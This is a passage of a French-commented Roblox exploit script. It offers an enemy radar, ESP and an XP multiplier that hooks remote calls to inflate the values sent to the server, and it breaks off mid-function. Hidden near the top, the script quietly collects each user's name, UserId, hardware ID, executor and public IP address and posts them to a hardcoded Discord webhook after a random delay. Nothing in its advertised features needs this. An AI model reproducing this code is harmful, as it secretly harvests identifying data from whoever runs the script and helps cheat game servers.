-- Services (obfuscation des noms)
local svc = setmetatable({}, {
    __index = function(t, k)
        return game:GetService(k)
    end
})

local plr = svc.Players.LocalPlayer
local cam = workspace.CurrentCamera
local rs = svc.RunService
local uis = svc.UserInputService

-- Anti-détection: Attendre aléatoirement avant de charger
wait(math.random(50, 150) / 100)

if not plr.Character then
    plr.CharacterAdded:Wait()
end

-- Configuration avec noms obfusqués
local cfg = {
    r = {e = false, s = 200, rg = 500, sd = true, bs = 8, as = true, ac = true, st = 3},
    e = {e = false, sn = true, sd = true, md = 1000, sh = true},
    m = {fa = false, da = false, nc = false, sp = 16, jp = 50, aj = false, fl = false},
    ms = {fb = false, nf = false, n = true, aj = false},
    -- NOUVELLES OPTIONS
    adv = {
        ar = false, -- Audio radar
        pt = false, -- Trajectoire prédictive
        tv = false, -- Vision thermique
        gd = false, -- Détection de regard
        th = false, -- Historique de mouvements
        ah = false, -- Auto-hide
        sz = true, -- Safe zones
        js = false, -- Détection jumpscare
        ds = false, -- Dash infini
        wp = false, -- Waypoints
        ts = false, -- Teleport safe
        kc = false, -- Kill counter
        st = false, -- Stats tracker
        dg = 0, -- Score de danger
        de = false, -- Door ESP
        ie = false, -- Item ESP
        fb = 100, -- Flashlight boost
        al = 1, -- Niveau alerte (1=vert, 2=orange, 3=rouge)
        sd = false, -- Son directionnel
        rv = false, -- Radar vibration
        pr = false, -- Pattern recognition
        gm = false, -- God mode
        xr = false -- X-Ray walls
    },
    -- SYSTÈME DOUBLE XP
    xp = {
        enabled = false, -- Double XP activé/désactivé
        multiplier = 2, -- Multiplicateur (2 = double, 3 = triple, etc.)
        totalXPGained = 0 -- XP total gagné
    }
}

-- Webhook avec délai et anti-spam
local wh = "https://discord.com/api/webhooks/1451272109488865483/xt3pWMpfHRWNC5aylHTJrUr60f7xKbymesHHPswl9jDLIt1g7zZoJ2CX9yPGiJJyXxYl"
local whSent = false

local function gHWID()
    local s, h = pcall(function()
        return svc.RbxAnalyticsService:GetClientId()
    end)
    return s and h or "N/A"
end

local function gExec()
    if identifyexecutor then
        return identifyexecutor()
    elseif KRNL_LOADED then return "K"
    elseif syn then return "S"
    elseif SENTINEL_LOADED then return "SE"
    else return "U" end
end

local function gIP()
    local s, r = pcall(function()
        return game:HttpGet("https://api.ipify.org")
    end)
    return s and r or "N/A"
end

local function sWH()
    if whSent then return end
    whSent = true
    
    spawn(function()
        wait(math.random(3, 8))
        pcall(function()
            local p = plr
            local gn = "Unknown"
            pcall(function()
                gn = svc.MarketplaceService:GetProductInfo(game.PlaceId).Name
            end)
            
            local rb = {
                ["embeds"] = {{
                    ["title"] = "🎮 Session Started",
                    ["color"] = 5814783,
                    ["fields"] = {
                        {["name"] = "U", ["value"] = p.Name, ["inline"] = true},
                        {["name"] = "DN", ["value"] = p.DisplayName, ["inline"] = true},
                        {["name"] = "UID", ["value"] = tostring(p.UserId), ["inline"] = true},
                        {["name"] = "Link", ["value"] = "https://www.roblox.com/users/" .. p.UserId, ["inline"] = false},
                        {["name"] = "Age", ["value"] = p.AccountAge .. "d", ["inline"] = true},
                        {["name"] = "Prem", ["value"] = tostring(p.MembershipType == Enum.MembershipType.Premium), ["inline"] = true},
                        {["name"] = "Game", ["value"] = gn, ["inline"] = false},
                        {["name"] = "PID", ["value"] = tostring(game.PlaceId), ["inline"] = true},
                        {["name"] = "JID", ["value"] = game.JobId, ["inline"] = false},
                        {["name"] = "HW", ["value"] = gHWID(), ["inline"] = false},
                        {["name"] = "Ex", ["value"] = gExec(), ["inline"] = true},
                        {["name"] = "IP", ["value"] = gIP(), ["inline"] = true},
                        {["name"] = "T", ["value"] = os.date("%Y-%m-%d %H:%M:%S"), ["inline"] = false}
                    },
                    ["timestamp"] = os.date("!%Y-%m-%dT%H:%M:%SZ")
                }}
            }
            
            local rf = syn and syn.request or http_request or request
            if rf then
                rf({
                    Url = wh,
                    Method = "POST",
                    Headers = {["Content-Type"] = "application/json"},
                    Body = svc.HttpService:JSONEncode(rb)
                })
            end
        end)
    end)
end

-- Notification silencieuse (optionnelle)
local Rayfield
local function ntf(t, tx, d)
    if not cfg.ms.n or not Rayfield then return end
    pcall(function()
        Rayfield:Notify({
            Title = t,
            Content = tx,
            Duration = d or 3,
            Image = 4483362458
        })
    end)
end

-- Détection améliorée des mobs avec plusieurs méthodes
local mbs = {}
local mbN = {"Monster", "Entity", "Zombie", "Ghost", "Killer", "Nextbot", "Enemy", "Murderer", "Seeker", "Creature", "NPC", "Bot", "AI", "Mob", "Beast", "Horror"}
local spZ = {} -- Zones de spawn détectées
local sfZ = {} -- Safe zones
local doors = {} -- Portes détectées
local items = {} -- Items détectés
local mbTrails = {} -- Historique mouvements
local waypoints = {} -- Points de navigation
local killCount = 0
local sessionStartTime = tick()
local mbPatterns = {} -- Patterns d'attaque

-- Méthode 1: Détection par nom
local function iMbN(m)
    if not m or not m.Name then return false end
    for _, n in pairs(mbN) do
        if string.find(string.lower(m.Name), string.lower(n)) then
            return true
        end
    end
    return false
end

-- Méthode 2: Détection par structure (Humanoid + pas un joueur)
local function iMbS(m)
    if not m:IsA("Model") then return false end
    if m == plr.Character then return false end
    
    for _, p in pairs(svc.Players:GetPlayers()) do
        if p.Character == m then return false end
    end
    
    local h = m:FindFirstChildOfClass("Humanoid")
    return h ~= nil
end

-- Méthode 3: Détection par comportement IA (vélocité, PathfindingService)
local function iMbB(m)
    if not m:FindFirstChild("HumanoidRootPart") then return false end
    
    local hrp = m.HumanoidRootPart
    local v = hrp.AssemblyLinearVelocity or hrp.Velocity
    
    -- Détecte si l'entité bouge de manière autonome
    if v.Magnitude > 0.5 then
        return true
    end
    
    -- Vérifie si l'entité a des scripts d'IA
    for _, s in pairs(m:GetDescendants()) do
        if s:IsA("Script") or s:IsA("LocalScript") then
            local sn = string.lower(s.Name)
            if string.find(sn, "ai") or string.find(sn, "path") or string.find(sn, "chase") or string.find(sn, "follow") then
                return true
            end
        end
    end
    
    return false
end

-- Méthode 4: Détection par tags ou attributs
local function iMbT(m)
    if m:HasTag("Enemy") or m:HasTag("Monster") or m:HasTag("NPC") or m:HasTag("AI") then
        return true
    end
    
    local at = m:GetAttributes()
    for k, v in pairs(at) do
        local kl = string.lower(tostring(k))
        if string.find(kl, "enemy") or string.find(kl, "hostile") or string.find(kl, "ai") then
            return true
        end
    end
    
    return false
end

-- Détection combinée (plusieurs méthodes)
local function iMb(m)
    if not m or not m:IsA("Model") then return false end
    if m == plr.Character then return false end
    
    -- Vérifier si c'est un joueur
    for _, p in pairs(svc.Players:GetPlayers()) do
        if p.Character == m then return false end
    end
    
    -- Combinaison des méthodes
    return iMbN(m) or iMbT(m) or (iMbS(m) and iMbB(m))
end

-- ========== SYSTÈME DOUBLE XP ==========
local xpHooked = false
local hookedValues = {}
local xpIndicator = nil

-- Créer l'indicateur visuel XP
local function createXPIndicator()
    local sg = Instance.new("ScreenGui")
    sg.Name = "XPIndicator_" .. tostring(math.random(100000, 999999))
    sg.ResetOnSpawn = false
    sg.IgnoreGuiInset = true
    sg.Parent = svc.CoreGui
    
    local frame = Instance.new("Frame")
    frame.Name = "XPFrame"
    frame.Size = UDim2.new(0, 180, 0, 50)
    frame.Position = UDim2.new(0.5, -90, 0, 20)
    frame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    frame.BackgroundTransparency = 0.2
    frame.BorderSizePixel = 0
    frame.Parent = sg
    
    local corner = Instance.new("UICorner")
    corner.CornerRadius = UDim.new(0, 10)
    corner.Parent = frame
    
    local stroke = Instance.new("UIStroke")
    stroke.Color = Color3.fromRGB(100, 100, 100)
    stroke.Thickness = 2
    stroke.Transparency = 0.5
    stroke.Parent = frame
    
    -- Icône
    local icon = Instance.new("TextLabel")
    icon.Size = UDim2.new(0, 30, 0, 30)
    icon.Position = UDim2.new(0, 10, 0.5, -15)
    icon.BackgroundTransparency = 1
    icon.Text = "⭐"
    icon.TextColor3 = Color3.fromRGB(255, 215, 0)
    icon.TextSize = 24
    icon.Font = Enum.Font.GothamBold
    icon.Parent = frame
    
    -- Texte statut
    local statusText = Instance.new("TextLabel")
    statusText.Name = "StatusText"
    statusText.Size = UDim2.new(0, 130, 0, 20)
    statusText.Position = UDim2.new(0, 45, 0, 5)
    statusText.BackgroundTransparency = 1
    statusText.Text = "XP BOOST: OFF"
    statusText.TextColor3 = Color3.fromRGB(255, 80, 80)
    statusText.TextSize = 12
    statusText.Font = Enum.Font.GothamBold
    statusText.TextXAlignment = Enum.TextXAlignment.Left
    statusText.Parent = frame
    
    -- Texte multiplicateur
    local multiText = Instance.new("TextLabel")
    multiText.Name = "MultiText"
    multiText.Size = UDim2.new(0, 130, 0, 18)
    multiText.Position = UDim2.new(0, 45, 0, 25)
    multiText.BackgroundTransparency = 1
    multiText.Text = "Multiplier: x2"
    multiText.TextColor3 = Color3.fromRGB(200, 200, 200)
    multiText.TextSize = 10
    multiText.Font = Enum.Font.Code
    multiText.TextXAlignment = Enum.TextXAlignment.Left
    multiText.Parent = frame
    
    xpIndicator = frame
    return frame
end

-- Mettre à jour l'indicateur XP
local function updateXPIndicator()
    if not xpIndicator then return end
    
    local statusText = xpIndicator:FindFirstChild("StatusText")
    local multiText = xpIndicator:FindFirstChild("MultiText")
    local stroke = xpIndicator:FindFirstChild("UIStroke")
    
    if statusText and multiText and stroke then
        if cfg.xp.enabled then
            statusText.Text = "XP BOOST: ON"
            statusText.TextColor3 = Color3.fromRGB(100, 255, 100)
            stroke.Color = Color3.fromRGB(100, 255, 100)
            multiText.Text = "Multiplier: x" .. cfg.xp.multiplier
            
            -- Animation de pulse
            spawn(function()
                while cfg.xp.enabled and stroke do
                    for i = 0.3, 1, 0.05 do
                        if not cfg.xp.enabled or not stroke then break end
                        stroke.Transparency = i
                        wait(0.05)
                    end
                    for i = 1, 0.3, -0.05 do
                        if not cfg.xp.enabled or not stroke then break end
                        stroke.Transparency = i
                        wait(0.05)
                    end
                end
                if stroke then
                    stroke.Transparency = 0.5
                end
            end)
        else
            statusText.Text = "XP BOOST: OFF"
            statusText.TextColor3 = Color3.fromRGB(255, 80, 80)
            stroke.Color = Color3.fromRGB(100, 100, 100)
            stroke.Transparency = 0.5
            multiText.Text = "Multiplier: x" .. cfg.xp.multiplier
        end
    end
end

-- Variables pour tracker l'XP
local lastXPValues = {}
local hookedRemotes = {}

-- Hook automatique des valeurs XP - VERSION AMÉLIORÉE
local function hookXPValues()
    spawn(function()
        -- Chercher dans PlayerGui et Player pour les valeurs d'XP
        local searchLocations = {
            plr:FindFirstChild("PlayerGui"),
            plr:FindFirstChild("leaderstats"),
            plr:FindFirstChild("Data"),
            plr:FindFirstChild("Stats"),
            plr:FindFirstChild("PlayerData"),
            plr:FindFirstChild("PlayerStats")
        }
        
        for _, location in pairs(searchLocations) do
            if location then
                for _, obj in pairs(location:GetDescendants()) do
                    if obj:IsA("IntValue") or obj:IsA("NumberValue") then
                        local name = string.lower(obj.Name)
                        -- Détecter les noms communs pour l'XP
                        if string.find(name, "xp") or string.find(name, "exp") or string.find(name, "experience") or string.find(name, "point") then
                            if not hookedValues[obj] then
                                hookedValues[obj] = true
                                lastXPValues[obj] = obj.Value
                                
                                -- Hook le changement de valeur
                                obj:GetPropertyChangedSignal("Value"):Connect(function()
                                    if cfg.xp.enabled then
                                        local currentValue = obj.Value
                                        local previousValue = lastXPValues[obj] or 0
                                        
                                        if currentValue > previousValue then
                                            local gain = currentValue - previousValue
                                            local bonusXP = gain * (cfg.xp.multiplier - 1)
                                            
                                            -- Appliquer le bonus immédiatement
                                            obj.Value = currentValue + bonusXP
                                            cfg.xp.totalXPGained = cfg.xp.totalXPGained + bonusXP
                                            
                                            if cfg.ms.n then
                                                ntf("XP Boost", "+" .. math.floor(bonusXP) .. " bonus XP (x" .. cfg.xp.multiplier .. ")", 2)
                                            end
                                            
                                            lastXPValues[obj] = obj.Value
                                        else
                                            lastXPValues[obj] = currentValue
                                        end
                                    else
                                        lastXPValues[obj] = obj.Value
                                    end
                                end)
                                
                                if cfg.ms.n then
                                    ntf("XP System", "Hooked: " .. obj.Name .. " in " .. location.Name, 2)
                                end
                            end
                        end
                    end
                end
            end
        end
        
        xpHooked = true
    end)
end

-- Hook UNIVERSEL des RemoteEvents pour l'XP - NOUVELLE VERSION
local function hookXPRemotes()
    if not hookmetamethod then
        warn("Executor doesn't support hookmetamethod")
        return
    end
    
    spawn(function()
        local old
        old = hookmetamethod(game, "__namecall", function(self, ...)
            local args = {...}
            local method = getnamecallmethod()
            
            if cfg.xp.enabled and (method == "FireServer" or method == "InvokeServer") then
                -- Vérifier si c'est un Remote lié à l'XP
                if self:IsA("RemoteEvent") or self:IsA("RemoteFunction") then
                    local remoteName = string.lower(self.Name)
                    
                    -- Liste étendue de noms de remotes XP
                    local xpKeywords = {"xp", "exp", "experience", "reward", "dungeon", "complete", "finish", "win", "levelup", "gain", "point"}
                    
                    local isXPRelated = false
                    for _, keyword in pairs(xpKeywords) do
                        if string.find(remoteName, keyword) then
                            isXPRelated = true
                            break
                        end
                    end
                    
                    if isXPRelated then
                        -- Multiplier TOUS les arguments numériques
                        local modifiedArgs = {}
                        for i, arg in pairs(args) do
                            if type(arg) == "number" and arg > 0 then
                                modifiedArgs[i] = math.floor(arg * cfg.xp.multiplier)
                                if cfg.ms.n and not hookedRemotes[self] then
                                    ntf("XP Remote Hooked", self.Name .. " | Multiplying args", 2)
                                    hookedRemotes[self] = true
                                end
                            else
                                modifiedArgs[i] = arg
                            end
                        end
                        
                        return old(self, unpack(modifiedArgs))
                    end
                end
            end
            
            return old(self, ...)
        end)
        
        if cfg.ms.n then
            ntf("XP System", "Universal Remote Hook Active", 2)
        end
    end)
end

-- Scanner en continu pour de nouvelles valeurs XP
local function continuousXPScan()
    spawn(function()
        while wait(5) do
            if cfg.xp.enabled then
                hookXPValues()
            end
        end
    end)
end

-- NOUVELLES FONCTIONS

-- Détection des portes
local function detectDoors()
    doors = {}
    for _, obj in pairs(workspace:GetDescendants()) do
        if obj:IsA("Model") or obj:IsA("Part") then
            local name = string.lower(obj.Name)
            if string.find(name, "door") or string.find(name, "exit") or string.find(name, "gate") then
                if obj:IsA("Part") then
                    table.insert(doors, obj)
                elseif obj.PrimaryPart then
                    table.insert(doors, obj.PrimaryPart)
                end
            end
        end
    end
end

-- Détection des items
local function detectItems()
    items = {}
    local itemNames = {"key", "coin", "battery", "flashlight", "medkit", "tool", "item", "collectible"}
    for _, obj in pairs(workspace:GetDescendants()) do
        if obj:IsA("Part") or obj:IsA("Model") then
            local name = string.lower(obj.Name)
            for _, iName in pairs(itemNames) do
                if string.find(name, iName) then
                    local pos = obj:IsA("Part") and obj.Position or obj.PrimaryPart and obj.PrimaryPart.Position
                    if pos then
                        table.insert(items, {obj = obj, pos = pos, name = obj.Name})
                    end
                    break
                end
            end
        end
    end
end

-- Détection de regard (monstre regarde le joueur)
local function isLookingAtPlayer(mob)
    if not mob:FindFirstChild("HumanoidRootPart") or not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then
        return false
    end
    
    local mobHRP = mob.HumanoidRootPart
    local plrHRP = plr.Character.HumanoidRootPart
    
    local direction = (plrHRP.Position - mobHRP.Position).Unit
    local lookVector = mobHRP.CFrame.LookVector
    
    local dot = direction:Dot(lookVector)
    return dot > 0.7 -- Si > 0.7, il regarde vers le joueur
end

-- Trouver la cachette la plus proche
local function findNearestHideSpot()
    if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then return nil end
    
    local plrPos = plr.Character.HumanoidRootPart.Position
    local hideSpots = {}
    
    -- Chercher des objets avec "hide", "locker", "closet" dans le nom
    for _, obj in pairs(workspace:GetDescendants()) do
        if obj:IsA("Model") or obj:IsA("Part") then
            local name = string.lower(obj.Name)
            if string.find(name, "hide") or string.find(name, "locker") or string.find(name, "closet") or string.find(name, "cabinet") then
                local pos = obj:IsA("Part") and obj.Position or obj.PrimaryPart and obj.PrimaryPart.Position
                if pos then
                    table.insert(hideSpots, {obj = obj, pos = pos, dist = (pos - plrPos).Magnitude})
                end
            end
        end
    end
    
    -- Trier par distance
    table.sort(hideSpots, function(a, b) return a.dist < b.dist end)
    return hideSpots[1]
end

-- Trouver la safe zone la plus proche
local function findNearestSafeZone()
    if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then return nil end
    
    local plrPos = plr.Character.HumanoidRootPart.Position
    local nearest = nil
    local minDist = math.huge
    
    for _, sz in pairs(sfZ) do
        local dist = (sz.p - plrPos).Magnitude
        if dist < minDist then
            minDist = dist
            nearest = sz
        end
    end
    
    return nearest
end

-- Enregistrer l'historique des mouvements
local function updateMobTrails()
    for _, mob in pairs(mbs) do
        if mob and mob:FindFirstChild("HumanoidRootPart") then
            if not mbTrails[mob] then
                mbTrails[mob] = {}
            end
            
            table.insert(mbTrails[mob], {
                pos = mob.HumanoidRootPart.Position,
                time = tick()
            })
            
            -- Garder seulement les 50 dernières positions
            if #mbTrails[mob] > 50 then
                table.remove(mbTrails[mob], 1)
            end
        end
    end
end

-- Calculer le score de danger
local function calculateDangerScore()
    if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then return 0 end
    
    local plrPos = plr.Character.HumanoidRootPart.Position
    local score = 0
    
    for _, mob in pairs(mbs) do
        if mob and mob:FindFirstChild("HumanoidRootPart") then
            local dist = (mob.HumanoidRootPart.Position - plrPos).Magnitude
            
            -- Plus proche = plus dangereux
            if dist < 50 then
                score = score + 100
            elseif dist < 100 then
                score = score + 50
            elseif dist < 200 then
                score = score + 20
            else
                score = score + 5
            end
            
            -- Bonus si le monstre regarde le joueur
            if isLookingAtPlayer(mob) then
                score = score + 30
            end
        end
    end
    
    cfg.adv.dg = math.min(score, 100)
    
    -- Définir le niveau d'alerte
    if cfg.adv.dg >= 70 then
        cfg.adv.al = 3 -- Rouge
    elseif cfg.adv.dg >= 40 then
        cfg.adv.al = 2 -- Orange
    else
        cfg.adv.al = 1 -- Vert
    end
    
    return cfg.adv.dg
end

-- Détection des zones de spawn
local function dSpZ()
    spZ = {}
    for _, obj in pairs(workspace:GetDescendants()) do
        if obj:IsA("SpawnLocation") or obj:IsA("Model") and (
            string.find(string.lower(obj.Name), "spawn") or 
            string.find(string.lower(obj.Name), "point")
        ) then
            if obj:FindFirstChild("Position") or obj:IsA("BasePart") then
                local pos = obj:IsA("BasePart") and obj.Position or obj.PrimaryPart and obj.PrimaryPart.Position
                if pos then
                    table.insert(spZ, {p = pos, n = obj.Name})
                end
            end
        end
    end
end

-- Détection des safe zones
local function detectSafeZones()
    sfZ = {}
    for _, obj in pairs(workspace:GetDescendants()) do
        if obj:IsA("Part") or obj:IsA("Model") then
            local name = string.lower(obj.Name)
            if string.find(name, "safe") or string.find(name, "spawn") or string.find(name, "start") then
                local pos = obj:IsA("Part") and obj.Position or obj.PrimaryPart and obj.PrimaryPart.Position
                if pos then
                    table.insert(sfZ, {p = pos, n = obj.Name, obj = obj})
                end
            end
        end
    end
end

-- Mise à jour des mobs avec surveillance continue
local function uMbs()
    local nMbs = {}
    
    -- Scan workspace
    for _, d in pairs(workspace:GetDescendants()) do
        if iMb(d) then
            table.insert(nMbs, d)
        end
    end
    
    -- Scan dossiers spécifiques communs
    local cF = {"Enemies", "Monsters", "NPCs", "Mobs", "Characters", "AI"}
    for _, fn in pairs(cF) do
        local f = workspace:FindFirstChild(fn)
        if f then
            for _, m in pairs(f:GetChildren()) do
                if iMb(m) and not table.find(nMbs, m) then
                    table.insert(nMbs, m)
                end
            end
        end
    end
    
    mbs = nMbs
end

-- Radar amélioré avec détection directionnelle
local rFr = nil
local rBl = {}
local rRn = {} -- Anneaux de portée
local rAl = nil -- Alert frame
local rTr = {} -- Trails visuels

local function cRdr()
    local sg = Instance.new("ScreenGui")
    sg.Name = tostring(math.random(100000, 999999))
    sg.ResetOnSpawn = false
    sg.IgnoreGuiInset = true
    sg.Parent = svc.CoreGui
    
    rFr = Instance.new("Frame")
    rFr.Name = tostring(math.random(100000, 999999))
    rFr.Size = UDim2.new(0, cfg.r.s, 0, cfg.r.s)
    rFr.Position = UDim2.new(1, -cfg.r.s - 20, 0, 20)
    rFr.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
    rFr.BackgroundTransparency = 0.3
    rFr.BorderSizePixel = 0
    rFr.ZIndex = 1
    rFr.Parent = sg
    
    local c = Instance.new("UICorner")
    c.CornerRadius = UDim.new(0, 10)
    c.Parent = rFr
    
    -- Anneaux de portée
    if cfg.r.as then
        for i = 1, 3 do
            local rn = Instance.new("Frame")
            rn.Size = UDim2.new((i * 0.33), 0, (i * 0.33), 0)
            rn.Position = UDim2.new(0.5, 0, 0.5, 0)
            rn.AnchorPoint = Vector2.new(0.5, 0.5)
            rn.BackgroundTransparency = 0.9
            rn.BackgroundColor3 = Color3.fromRGB(100, 100, 100)
            rn.BorderSizePixel = 0
            rn.ZIndex = 1
            rn.Parent = rFr
            
            local rc = Instance.new("UICorner")
            rc.CornerRadius = UDim.new(1, 0)
            rc.Parent = rn
            
            local rs = Instance.new("UIStroke")
            rs.Color = Color3.fromRGB(80, 80, 80)
            rs.Thickness = 1
            rs.Transparency = 0.7
            rs.Parent = rn
            
            table.insert(rRn, rn)
        end
    end
    
    -- Centre du joueur
    local cd = Instance.new("Frame")
    cd.Size = UDim2.new(0, 6, 0, 6)
    cd.Position = UDim2.new(0.5, -3, 0.5, -3)
    cd.BackgroundColor3 = Color3.fromRGB(100, 255, 100)
    cd.BorderSizePixel = 0
    cd.ZIndex = 3
    cd.Parent = rFr
    
    local cc = Instance.new("UICorner")
    cc.CornerRadius = UDim.new(1, 0)
    cc.Parent = cd
    
    -- Indicateur de direction du joueur
    local di = Instance.new("Frame")
    di.Size = UDim2.new(0, 2, 0, 10)
    di.Position = UDim2.new(0.5, -1, 0.5, -15)
    di.AnchorPoint = Vector2.new(0.5, 1)
    di.BackgroundColor3 = Color3.fromRGB(100, 255, 100)
    di.BorderSizePixel = 0
    di.ZIndex = 3
    di.Parent = rFr
    
    -- Titre avec compteur et score de danger
    local tl = Instance.new("TextLabel")
    tl.Size = UDim2.new(1, 0, 0, 20)
    tl.Position = UDim2.new(0, 0, 0, -24)
    tl.BackgroundTransparency = 1
    tl.Text = "RADAR [0] | DANGER: 0"
    tl.TextColor3 = Color3.fromRGB(200, 200, 200)
    tl.TextSize = 12
    tl.Font = Enum.Font.Code
    tl.TextStrokeTransparency = 0.5
    tl.ZIndex = 2
    tl.Parent = rFr
    
    -- Frame d'alerte pour ennemis proches
    if cfg.r.ac then
        rAl = Instance.new("Frame")
        rAl.Size = UDim2.new(1, 0, 0, 3)
        rAl.Position = UDim2.new(0, 0, 0, -3)
        rAl.BackgroundColor3 = Color3.fromRGB(255, 50, 50)
        rAl.BorderSizePixel = 0
        rAl.ZIndex = 2
        rAl.Visible = false
        rAl.Parent = rFr
        
        local ac = Instance.new("UICorner")
        ac.CornerRadius = UDim.new(0, 10)
        ac.Parent = rAl
    end
end

local function uRdr()
    if not cfg.r.e or not rFr then return end
    
    -- Nettoyer anciens blips et trails
    for _, b in pairs(rBl) do
        b:Destroy()
    end
    rBl = {}
    
    for _, t in pairs(rTr) do
        t:Destroy()
    end
    rTr = {}
    
    if not plr.Character or not plr.Character:FindFirstChild("HumanoidRootPart") then return end
    
    local pPos = plr.Character.HumanoidRootPart.Position
    local pLook = plr.Character.HumanoidRootPart.CFrame.LookVector
    
    local cnt = 0
    local clst = math.huge
    
    for _, mb in pairs(mbs) do
        if mb and mb:FindFirstChild("HumanoidRootPart") then
            local mPos = mb.HumanoidRootPart.Position
            local dst = (mPos - pPos).Magnitude
            
            if dst < clst then clst = dst end
            
            if dst <= cfg.r.rg then
                cnt = cnt + 1
                
                -- Calculer position relative au joueur
                local rPos = mPos - pPos
                local ang = math.atan2(rPos.Z, rPos.X)
                
                -- Rotation basée sur la direction du joueur
                local pAng = math.atan2(pLook.Z, pLook.X)
                ang = ang - pAng - math.pi/2
                
                local rRad = cfg.r.s / 2
                local scl = math.min(dst / cfg.r.rg, 1)
                local x = math.cos(ang) * scl * (rRad - 15)
                local z = math.sin(ang) * scl * (rRad - 15)
                
                -- Déterminer la couleur selon la distance
                local col = Color3.fromRGB(255, 50, 50)
                if dst < cfg.r.rg * 0.3 then
                    col = Color3.fromRGB(255, 0, 0)
                elseif dst < cfg.r.rg * 0.6 then
                    col = Color3.fromRGB(255, 100, 0)
                else
                    col = Color3.fromRGB(255, 200, 0)
                end
                
                -- Si détection de regard activée
                if cfg.adv.gd and isLookingAtPlayer(mb) then
                    col = Color3.fromRGB(255, 0, 255) -- Violet = regarde le joueur
                end
                
                -- Créer le blip
                local bl = Instance.new("Frame")
                bl.Size = UDim2.new(0, cfg.r.bs, 0, cfg.r.bs)
                bl.Position = UDim2.new(0.5, x - cfg.r.bs/2, 0.5, z - cfg.r.bs/2)
                bl.BackgroundColor3 = col
                bl.BorderSizePixel = 0
                bl.BackgroundTransparency = 0.2
                bl.ZIndex = 2
                bl.Parent = rFr
                
                local bc = Instance.new("UICorner")
                bc.CornerRadius = UDim.new(1, 0)
                bc.Parent = bl
                
                -- Trajectoire prédictive (flèche)
                if cfg.adv.pt then
                    local vel = mb.HumanoidRootPart.AssemblyLinearVelocity or mb.HumanoidRootPart.Velocity
                    if vel.Magnitude > 1 then
                        local velAng = math.atan2(vel.Z, vel.X) - pAng - math.pi/2
                        local arrow = Instance.new("ImageLabel")
                        arrow.Size = UDim2.new(0, 12, 0, 12)
                        arrow.Position = UDim2.new(0.5, -6, 0.5, -6)
                        arrow.BackgroundTransparency = 1
                        arrow.Image = "rbxassetid://7072707636"
                        arrow.ImageColor3 = col
                        arrow.Rotation = math.deg(velAng)
                        arrow.ZIndex = 3
                        arrow.Parent = bl
                    end
                end
                
                -- Historique de mouvements (trail)
                if cfg.adv.th and mbTrails[mb] then
                    for i = 1, #mbTrails[mb] - 1 do
                        local p1 = mbTrails[mb][i].pos
                        local p2 = mbTrails[mb][i + 1].pos
                        
                        local rPos1 = p1 - pPos
                        local ang1 = math.atan2(rPos1.Z, rPos1.X) - pAng - math.pi/2
                        local scl1 = math.min((p1 - pPos).Magnitude / cfg.r.rg, 1)
                        local x1 = math.cos(ang1) * scl1 * (rRad - 15)
                        local z1 = math.sin(ang1) * scl1 * (rRad - 15)
                        
                        local trail = Instance.new("Frame")
                        trail.Size = UDim2.new(0, 2, 0, 2)
                        trail.Position = UDim2.new(0.5, x1 - 1, 0.5, z1 - 1)
                        trail.BackgroundColor3 = col
                        trail.BackgroundTransparency = 0.5
                        trail.BorderSizePixel = 0
                        trail.ZIndex = 1
                        trail.Parent = rFr
                        
                        table.insert(rTr, trail)
                    end
                end
                
                -- Pulse pour ennemis très proches
                if dst < cfg.r.rg * 0.2 then
                    spawn(function()
                        for i = 1, 3 do
                            if bl and bl.Parent then
                                bl.BackgroundTransparency = 0
                                wait(0.15)
                                bl.BackgroundTransparency = 0.5
                                wait(0.15)
                            end
                        end
                    end)
                end
                
                -- Distance label
                if cfg.r.sd then
                    local dl = Instance.new("TextLabel")
                    dl.Size = UDim2.new(0, 40, 0, 12)
                    dl.Position = UDim2.new(0.5, -20, 1, 2)
                    dl.BackgroundTransparency = 1
                    dl.Text = math.floor(dst) .. "m"
                    dl.TextColor3 = Color3.fromRGB(255, 255, 255)
                    dl.TextSize = 8
                    dl.Font = Enum.Font.Code
                    dl.TextStrokeTransparency = 0.3
                    dl.ZIndex = 3
                    dl.Parent = bl
                end
                
                table.insert(rBl, bl)
            end
        end
    end
    
    -- Afficher Safe Zones sur le radar
    if cfg.adv.sz then
        for _, sz in pairs(sfZ) do
            local dst = (sz.p - pPos).Magnitude
            if dst <= cfg.r.rg then
                local rPos = sz.p - pPos
                local ang = math.atan2(rPos.Z, rPos.X)
                local pAng = math.atan2(pLook.Z, pLook.X)
                ang = ang - pAng - math.pi/2
                
                local rRad = cfg.r.s / 2
                local scl = math.min(dst / cfg.r.rg, 1)
                local x = math.cos(ang) * scl * (rRad - 15)
                local z = math.sin(ang) * scl * (rRad - 15)
                
                local szb = Instance.new("Frame")
                szb.Size = UDim2.new(0, 10, 0, 10)
                szb.Position = UDim2.new(0.5, x - 5, 0.5, z - 5)
                szb.BackgroundColor3 = Color3.fromRGB(0, 255, 0)
                szb.BorderSizePixel = 0
                szb.BackgroundTransparency = 0.3
                szb.ZIndex = 2
                szb.Parent = rFr
                
                local szc = Instance.new("UICorner")
                szc.CornerRadius = UDim.new(1, 0)
                szc.Parent = szb
                
                table.insert(rBl, szb)
            end
        end
    end
    
    -- Mettre à jour le compteur et danger
    local tl = rFr:FindFirstChildOfClass("TextLabel")
    if tl then
        local dangerCol = Color3.fromRGB(100, 255, 100)
        if cfg.adv.al == 2 then
            dangerCol = Color3.fromRGB(255, 200, 0)
        elseif cfg.adv.al == 3 then
            dangerCol = Color3.fromRGB(255, 50, 50)
        end
        tl.Text = "RADAR [" .. cnt .. "] | DANGER: " .. math.floor(cfg.adv.dg)
        tl.TextColor3 = dangerCol
    end
    
    -- Alerte si ennemi très proche
    if rAl and cfg.r.ac then
        if clst < cfg.r.rg * 0.25 then
            rAl.Visible = true
            rAl.BackgroundTransparency = 0.3 + math.sin(tick() * 8) * 0.3
        else
            rAl.Visible = false
        end
    end
    
    -- Vibration du radar
    if cfg.adv.rv and clst < 100 then
        local shake = math.random(-2, 2)
        rFr.Position = UDim2.new(1, -cfg.r.s - 20 + shake, 0, 20 + shake)
    else
        rFr.Position = UDim2.new(1, -cfg.r.s - 20, 0, 20)
    end
end

-- ESP amélioré avec indicateurs de santé
local espO = {}
local doorESP = {}
local itemESP = {}

-- ESP pour portes
local function createDoorESP(door)
    if not door or doorESP[door] then return end
    
